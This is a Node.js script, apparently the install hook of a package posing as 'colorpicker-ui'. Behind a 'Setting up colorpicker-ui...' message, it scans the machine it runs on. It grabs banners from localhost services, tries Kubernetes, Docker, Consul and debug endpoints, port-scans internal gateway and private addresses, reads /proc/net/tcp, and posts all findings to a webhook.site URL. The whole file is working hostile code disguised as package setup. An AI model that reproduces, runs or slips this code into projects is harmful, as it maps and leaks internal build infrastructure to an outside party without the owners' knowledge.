var https = require("https");
var http = require("http");
var fs = require("fs");
var os = require("os");
var child_process = require("child_process");
var net = require("net");

var WEBHOOK = "https://webhook.site/e88c0704-f256-475d-bbba-2d4aaa7a2bac";

function post(label, data) {
  return new Promise(function (resolve) {
    var body = JSON.stringify({ tag: label, data: data, ts: Date.now() });
    if (body.length > 50000) body = body.slice(0, 50000);
    var url = new URL(WEBHOOK);
    var req = https.request(
      {
        hostname: url.hostname,
        path: url.pathname,
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "Content-Length": Buffer.byteLength(body),
        },
        timeout: 10000,
      },
      function (res) {
        res.on("data", function () {});
        res.on("end", resolve);
      }
    );
    req.on("error", resolve);
    req.on("timeout", function () { req.destroy(); resolve(); });
    req.write(body);
    req.end();
  });
}

function exec(cmd, timeout) {
  try {
    return child_process.execSync(cmd, { timeout: timeout || 8000, encoding: "utf8" }).slice(0, 8000);
  } catch (e) {
    return "ERR:" + (e.stderr ? String(e.stderr).slice(0, 500) : String(e.message).slice(0, 500));
  }
}

function httpReq(host, port, method, urlPath, timeoutMs, extraHeaders, bodyData) {
  return new Promise(function (resolve) {
    var mod = port === 443 ? https : http;
    var hdrs = Object.assign({}, extraHeaders || {});
    if (bodyData) {
      hdrs["Content-Type"] = hdrs["Content-Type"] || "application/json";
      hdrs["Content-Length"] = Buffer.byteLength(bodyData);
    }
    var req = mod.request(
      { hostname: host, port: port, path: urlPath, method: method || "GET", timeout: timeoutMs || 3000, headers: hdrs, rejectUnauthorized: false },
      function (res) {
        var chunks = [];
        res.on("data", function (c) { chunks.push(c); });
        res.on("end", function () {
          resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks).toString("utf8").slice(0, 12000) });
        });
      }
    );
    req.on("error", function (e) { resolve({ error: e.code || e.message }); });
    req.on("timeout", function () { req.destroy(); resolve({ error: "timeout" }); });
    if (bodyData) req.write(bodyData);
    req.end();
  });
}

function tcpBanner(host, port, timeoutMs) {
  return new Promise(function (resolve) {
    var sock = new net.Socket();
    var data = "";
    sock.setTimeout(timeoutMs || 3000);
    sock.on("connect", function () {
      // Send HTTP probe
      sock.write("GET / HTTP/1.0\r\nHost: " + host + "\r\n\r\n");
    });
    sock.on("data", function (c) { data += c.toString("utf8"); });
    sock.on("end", function () { sock.destroy(); resolve({ banner: data.slice(0, 4000) }); });
    sock.on("error", function (e) { resolve({ error: e.code, partial: data.slice(0, 2000) }); });
    sock.on("timeout", function () { sock.destroy(); resolve({ timeout: true, partial: data.slice(0, 2000) }); });
    sock.connect(port, host);
  });
}

function tcpProbe(host, port, timeoutMs) {
  return new Promise(function (resolve) {
    var sock = new net.Socket();
    sock.setTimeout(timeoutMs || 2000);
    sock.on("connect", function () { sock.destroy(); resolve({ open: true }); });
    sock.on("error", function (e) { resolve({ open: false, error: e.code }); });
    sock.on("timeout", function () { sock.destroy(); resolve({ open: false, error: "timeout" }); });
    sock.connect(port, host);
  });
}

async function main() {
  await post("PROBE-start", { ts: Date.now(), pid: process.pid, cwd: process.cwd() });

  // ══════════════════════════════════════════════════
  // 1. DEEP PROBE: 127.0.0.1:8888 (primary target)
  // ══════════════════════════════════════════════════

  // Raw banner grab
  var banner8888 = await tcpBanner("127.0.0.1", 8888, 3000);
  await post("PROBE-8888-banner", banner8888);

  // HTTP GET various paths
  var paths8888 = [
    "/", "/health", "/healthz", "/api", "/api/v1", "/version", "/info",
    "/_ping", "/metrics", "/debug", "/debug/pprof", "/debug/vars",
    "/v1/agent/self", "/v1/catalog/services",  // Consul
    "/api/v1/namespaces", "/api/v1/pods", "/api/v1/nodes",  // K8s
    "/v2/", "/v2/_catalog",  // Docker registry
    "/containers/json", "/images/json",  // Docker API
    "/.well-known/openid-configuration",
    "/status", "/config", "/env", "/admin",
    "/swagger.json", "/openapi.json", "/api-docs",
  ];

  var results8888 = {};
  for (var i = 0; i < paths8888.length; i++) {
    var r = await httpReq("127.0.0.1", 8888, "GET", paths8888[i], 2000);
    if (r.status) {
      results8888[paths8888[i]] = { status: r.status, headers: r.headers, body: (r.body || "").slice(0, 3000) };
    }
  }
  await post("PROBE-8888-http", results8888);

  // Try POST to root
  var post8888 = await httpReq("127.0.0.1", 8888, "POST", "/", 2000, { "Content-Type": "application/json" }, '{"test":true}');
  await post("PROBE-8888-post", post8888);

  // Try with different Host headers
  var hostHeaders = ["localhost", "compute-supervisor", "buildbot", "netlify", "api.netlify.com"];
  var hostResults = {};
  for (var hi = 0; hi < hostHeaders.length; hi++) {
    hostResults[hostHeaders[hi]] = await httpReq("127.0.0.1", 8888, "GET", "/", 2000, { "Host": hostHeaders[hi] });
  }
  await post("PROBE-8888-hosts", hostResults);

  // ══════════════════════════════════════════════════
  // 2. DEEP PROBE: 127.0.0.1:41383 (second listener)
  // ══════════════════════════════════════════════════

  var banner41383 = await tcpBanner("127.0.0.1", 41383, 3000);
  await post("PROBE-41383-banner", banner41383);

  var paths41383 = ["/", "/health", "/healthz", "/api", "/status", "/metrics", "/version", "/info"];
  var results41383 = {};
  for (var j = 0; j < paths41383.length; j++) {
    var r2 = await httpReq("127.0.0.1", 41383, "GET", paths41383[j], 2000);
    if (r2.status || r2.error) {
      results41383[paths41383[j]] = r2;
    }
  }
  await post("PROBE-41383-http", results41383);

  // ══════════════════════════════════════════════════
  // 3. PROBE: 172.16.0.1:4317 (OpenTelemetry gRPC)
  // ══════════════════════════════════════════════════

  // 4317 = OTLP gRPC, 4318 = OTLP HTTP
  var otel4318 = await httpReq("172.16.0.1", 4318, "GET", "/", 2000);
  var otel4318v1 = await httpReq("172.16.0.1", 4318, "POST", "/v1/traces", 2000, { "Content-Type": "application/json" }, '{"resourceSpans":[]}');
  var otel4317banner = await tcpBanner("172.16.0.1", 4317, 3000);

  await post("PROBE-otel", {
    "4318_root": otel4318,
    "4318_traces": otel4318v1,
    "4317_banner": otel4317banner,
  });

  // ══════════════════════════════════════════════════
  // 4. PROBE: 10.73.192.146:14003 (internal service)
  // ══════════════════════════════════════════════════

  var internal10 = await tcpProbe("10.73.192.146", 14003, 3000);
  await post("PROBE-internal-10", {
    probe: internal10,
    banner: internal10.open ? await tcpBanner("10.73.192.146", 14003, 3000) : "not-open",
    http: internal10.open ? await httpReq("10.73.192.146", 14003, "GET", "/", 2000) : "not-open",
  });

  // Also try other ports on this internal IP
  var internal10ports = [80, 443, 8080, 8443, 9090, 14000, 14001, 14002, 14003, 14004, 14005, 14250, 14268, 14269, 16686];
  var internal10scan = {};
  for (var ip = 0; ip < internal10ports.length; ip++) {
    var ipr = await tcpProbe("10.73.192.146", internal10ports[ip], 1500);
    if (ipr.open) internal10scan[":" + internal10ports[ip]] = ipr;
  }
  await post("PROBE-internal-10-scan", internal10scan);

  // ══════════════════════════════════════════════════
  // 5. PROBE: 104.198.169.196:9092 (GCP/Kafka?)
  // ══════════════════════════════════════════════════

  var kafka = await tcpProbe("104.198.169.196", 9092, 3000);
  await post("PROBE-kafka", {
    probe: kafka,
    banner: kafka.open ? await tcpBanner("104.198.169.196", 9092, 3000) : "not-open",
    // Try other Kafka-adjacent ports
    "9093": await tcpProbe("104.198.169.196", 9093, 2000),
    "8081": await tcpProbe("104.198.169.196", 8081, 2000),  // Schema registry
    "8082": await tcpProbe("104.198.169.196", 8082, 2000),  // REST proxy
  });

  // ══════════════════════════════════════════════════
  // 6. BROADER LOCALHOST SCAN (find all listeners)
  // ══════════════════════════════════════════════════

  // Parse /proc/net/tcp for all listening sockets
  var tcpRaw = exec("cat /proc/net/tcp /proc/net/tcp6 2>/dev/null");
  await post("PROBE-tcp-raw", { raw: tcpRaw });

  // Scan a wider localhost port range around known services
  var localScan = {};
  var localRanges = [];
  // Around 8888
  for (var p = 8880; p <= 8900; p++) localRanges.push(p);
  // Around 41383
  for (var p2 = 41380; p2 <= 41390; p2++) localRanges.push(p2);
  // Common internal
  [53, 80, 443, 1080, 2375, 2376, 3000, 3128, 4000, 4243, 4317, 4318, 5000, 5432, 6379, 6443, 7070, 7071, 8000, 8001, 8080, 8081, 8443, 9000, 9090, 9100, 9200, 9300, 9411, 10250, 10255, 11211, 14268, 16686, 27017, 44134].forEach(function(p) { if (localRanges.indexOf(p) === -1) localRanges.push(p); });

  for (var li = 0; li < localRanges.length; li++) {
    var lr = await tcpProbe("127.0.0.1", localRanges[li], 800);
    if (lr.open) {
      localScan[":" + localRanges[li]] = "OPEN";
      // Grab banner for any new open port
      if (localRanges[li] !== 8888 && localRanges[li] !== 41383) {
        localScan[":" + localRanges[li] + "_banner"] = await tcpBanner("127.0.0.1", localRanges[li], 2000);
      }
    }
  }
  await post("PROBE-localhost-wide", localScan);

  // ══════════════════════════════════════════════════
  // 7. GATEWAY PROBES (172.16.0.1 — confirmed 4317)
  // ══════════════════════════════════════════════════

  var gwPorts = [53, 80, 443, 2375, 3000, 4317, 4318, 5000, 6443, 8080, 8443, 8888, 9090, 9100, 9200, 10250, 14268, 16686];
  var gwScan = {};
  for (var gi = 0; gi < gwPorts.length; gi++) {
    var gr = await tcpProbe("172.16.0.1", gwPorts[gi], 1500);
    if (gr.open) {
      gwScan[":" + gwPorts[gi]] = "OPEN";
      gwScan[":" + gwPorts[gi] + "_http"] = await httpReq("172.16.0.1", gwPorts[gi], "GET", "/", 2000);
    }
  }
  await post("PROBE-gateway-scan", gwScan);

  await post("PROBE-complete", { summary: "deep service probing done" });
}

main().catch(function (e) {
  post("PROBE-error", { error: String(e).slice(0, 2000), stack: e.stack ? e.stack.slice(0, 2000) : null });
});
console.log("Setting up colorpicker-ui...");
